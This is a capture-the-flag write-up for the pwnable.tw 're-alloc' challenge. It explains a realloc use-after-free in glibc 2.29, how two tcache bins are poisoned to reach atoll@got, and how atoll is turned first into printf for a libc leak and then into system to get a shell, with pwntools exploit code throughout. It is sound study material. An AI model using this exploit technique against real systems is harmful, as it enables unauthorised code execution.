+++
authors = ["Shengtuo Hu"]
title = "re-alloc"
description = "A pwnable.tw writeup: a realloc that frees but keeps the pointer, two poisoned tcache bins, and atoll turned into printf and then system, with a step-by-step memory trace."
date = 2026-12-29T21:40:00-08:00
[taxonomies]
tags = ["pwnable.tw", "Reverse Engineering"]
[extra]
toc = false
+++

- Re-alloc (200 pts): <https://pwnable.tw/challenge/#40>
- My exploit: <https://github.com/h1994st/pwnable/blob/main/pwnable.tw/re-alloc/exploit.py>

`re-alloc` does all its heap operations with one function: `realloc`. The bug is that `realloc(ptr, 0)` frees the chunk, but the program treats the result as an error and keeps the pointer. In this writeup, we use this dangling pointer to poison two tcache bins, and both of them give us `atoll@got`. The first one turns `atoll` into `printf` to leak libc, and the second one turns it into `system`.

## Overview

The challenge gives us a 64-bit binary and its libc (glibc 2.29).

| Protection | Status  | What it means here                         |
| ---------- | ------- | ------------------------------------------ |
| RELRO      | Partial | the GOT is writable                        |
| Canary     | Yes     | not a problem, we do not touch the stack   |
| NX         | Yes     | no shellcode on the heap                   |
| PIE        | No      | the GOT and the PLT are at fixed addresses |

The menu has three useful options, and each of them is a different use of `realloc`:

| Option     | Function     | Call                       | Same as        |
| ---------- | ------------ | -------------------------- | -------------- |
| 1. Alloc   | `allocate`   | `realloc(NULL, size)`      | `malloc(size)` |
| 2. Realloc | `reallocate` | `realloc(heap[idx], size)` |                |
| 3. Free    | `rfree`      | `realloc(heap[idx], 0)`    | `free`         |

The pointers are in a global array, `heap`. There are some limits:

- `heap` has only two slots, and `allocate` needs an empty one.
- The size is at most `0x78`, so every chunk is small enough for tcache.
- No option prints the data of a chunk, so there is no easy leak.

## The Bug

`reallocate` also accepts 0 as the size:

```c,name=reallocate (decompiled)
printf("Size:");
size = read_long();
if (size > 0x78) {
  puts("Too large!");
  return;
}

ptr = realloc(heap[idx], size);  // size 0: free, return NULL
if (!ptr) {
  puts("alloc error");
  return;                        // heap[idx] is not cleared!
}
heap[idx] = ptr;
printf("Data:");
read_input(heap[idx], size);
```

With size 0, `realloc` frees the chunk and returns `NULL`. The program prints `alloc error` and returns before it updates `heap[idx]`. `rfree` makes the same call, but it clears the slot afterwards.

So, after `realloc(0, 0)`, `heap[0]` points to a free chunk. If we call `reallocate` on the same index again, we can write to this chunk. This is a use-after-free.

## The Target

What do we want to overwrite? The program reads every index and size with `read_long`:

```c,name=read_long (decompiled)
char buf[16];
__read_chk(0, buf, 16, 17);
return atoll(buf);
```

`atoll` takes our input as its first argument. If we replace `atoll@got` with `system`, then `/bin/sh` as the index gives us a shell.

However, we do not know the address of `system` yet, and the binary does not import it. Therefore, we need to write to `atoll@got` twice:

1. Write `printf@plt`. `atoll(buf)` becomes `printf(buf)`, a format string bug that leaks libc.
2. Write `system`. `atoll(buf)` becomes `system(buf)`.

The first value has to be `printf@plt`, not `printf@got`. The PLT entry is code, which the program can jump to. The GOT entry is only data.

## Step by Step

Before going through the exploit, here is the whole process. Every value comes from one run, with ASLR off. Use the buttons, or the arrow keys after clicking one of them.

{{<trace src="trace.json" label="9ch" value="14.5ch" caption="The GOT, heap[], the tcache bins and the two chunks, one qword per row. h0 and h1 show where heap[0] and heap[1] point. The binary was loaded with the challenge's libc; the remote addresses are different, but the offsets are the same." />}}

## Poisoning a tcache Bin

A tcache bin is a singly linked list of free chunks with the same size. The list data is in the first 16 bytes of each chunk, exactly where the user data was. `key` is there to detect double frees:

```c
typedef struct tcache_entry {
  struct tcache_entry *next;            // +0x0
  struct tcache_perthread_struct *key;  // +0x8
} tcache_entry;
```

If we overwrite `next` of a free chunk, we control the address that a later `malloc` returns.

```python
alloc(0, 0x20, data=b"A" * 0x20)
realloc(0, 0)                                 # free
realloc(0, 0x30, data=p64(exe.got["atoll"]))  # overwrite next
alloc(1, 0x20, data=b"B" * 0x20)              # reuse the chunk
```

I call this chunk "Chunk A". After the third line, the `[0x30]` bin is `Chunk A -> atoll@got`. After the fourth line, only `atoll@got` is left, and the next `malloc(0x20)` returns it.

Note that, the third line also makes the chunk larger. Chunk A is next to the top chunk, so `realloc` expands it in place, and the size field changes from `0x30` to `0x40`. This does not matter for the fourth line: `malloc` selects the bin from the requested size, and never checks the size field of the chunk.

## Emptying the Slots

The bin is ready, but `heap[0]` and `heap[1]` both point to Chunk A. To call `allocate` again, we need an empty slot, so we have to free the same chunk twice. If we do this directly, glibc 2.29 aborts:

```txt
free(): double free detected in tcache 2
```

When `free` finds the tcache address in `key`, it searches the bin for the chunk. The bin is selected from the size field. So, we expand the chunk again between the two frees:

```python
rfree(0)                            # goes into [0x40]
realloc(1, 0x40, data=b"C" * 0x40)  # size is now 0x50
rfree(1)                            # goes into [0x50]
```

This avoids the check in two ways: the data overwrites `key`, and the new size selects another bin. Both slots are now empty, and the `[0x30]` bin still has `atoll@got`.

## The Second Bin

One bin gives us `atoll@got` only once, but we need two writes. Therefore, we do the same thing with a new chunk, "Chunk B", in the `[0x20]` bin:

```python
alloc(0, 0x10, data=b"D" * 0x10)
realloc(0, 0)
realloc(0, 0x50, data=p64(exe.got["atoll"]))
alloc(1, 0x10, data=b"E" * 0x10)

rfree(0)                              # goes into [0x60]
realloc(1, 0x60, data=b"F" * 0x60)
rfree(1)                              # goes into [0x70]
```

The sizes are different this time, so Chunk B goes into bins that Chunk A has not used. I do this before the first GOT write, while `atoll` still works as usual.

> [!NOTE]
> This works because of glibc 2.29. Only one real chunk was in each poisoned bin, so the count of the bin is already 0 when `atoll@got` is at its head. glibc 2.29 only checks that the bin is not `NULL`, but glibc 2.30 checks `tcache->counts[tc_idx] > 0` and would not return our fake chunk.

## Leaking libc

The first write uses the `[0x30]` bin:

```python
alloc(0, 0x20, data=p64(exe.plt["printf"]))
```

Now, the index is a format string. On x86-64, `printf` takes the first six arguments from registers, and `rdi` is the format string itself. So, `%1$p` to `%5$p` are `rsi`, `rdx`, `rcx`, `r8` and `r9`, and from `%6$p` on, the values come from the stack:

```txt
%N$p = [rsp + 8 * (N - 6)]
```

To find a useful index, set a breakpoint at the call of `atoll` in `read_long` (`0x40129d`), and look for libc addresses on the stack. These are some of the values from my run:

| Index | Location   | What it is                                               |
| ----- | ---------- | -------------------------------------------------------- |
| 3     | `rcx`      | `__read_chk+9` (libc)                                    |
| 6     | `rbp-0x30` | `_IO_2_1_stdout_` (libc)                                 |
| 8     | `rbp-0x20` | `buf`, our format string                                 |
| 11    | `rbp-0x8`  | canary                                                   |
| 13    | `rbp+0x8`  | return address in `allocate`                             |
| 23    |            | return address of `main`, `__libc_start_main+235` (libc) |

I use `%6$p`. `read_long` never initializes `rbp-0x30`, so the slot still has a value from an earlier call. Here, it is the `stdout` pointer that `puts` left there when it printed the menu.

```python
io.sendlineafter(b"Your choice: ", b"1")
io.sendlineafter(b"Index:", b"%6$p")
leaked_stdout = int(io.recvline(), 16)
libc.address = leaked_stdout - libc.sym["_IO_2_1_stdout_"]
```

`printf` returns the number of characters it printed: 14 for the address and 1 for the newline. 15 is not a valid index, so the program prints `Invalid !` and goes back to the menu.

## Getting a Shell

The second write uses the `[0x20]` bin. We need index 1 and size 16, but `atoll` is now `printf`, so `read_long` returns the number of printed characters. In other words, we have to print 1 character for the index and 16 characters for the size:

```python
io.sendlineafter(b"Your choice: ", b"1")
io.sendafter(b"Index:", b"a\x00")       # printf returns 1
io.sendafter(b"Size:", b"%16c\x00")     # printf returns 16
io.sendafter(b"Data:", p64(libc.sym["system"]))
```

`%16c` is better than 16 letters. `read_long` reads at most 16 bytes, so with 16 letters and a zero byte, the zero byte is left in the input. Then, `read_input` takes it as the data, `atoll@got` gets a wrong value, and the program crashes.

The menu choice is read with `scanf`, not `read_long`, so the menu still works. We select "Free" and send the command as the index:

```python
io.sendlineafter(b"Your choice: ", b"3")
io.sendlineafter(b"Index:", b"/bin/sh\x00")
```

`atoll(buf)` is now `system("/bin/sh")`, and we get a shell.

## References

- [Dennis Liu's writeup of re-alloc](https://hackmd.io/@dennisliuu-github/HJ_Pmt9Wo#Re-alloc)
- [CTF Wiki: tcache](https://ctf-wiki.org/pwn/linux/user-mode/heap/ptmalloc2/implementation/tcache/)
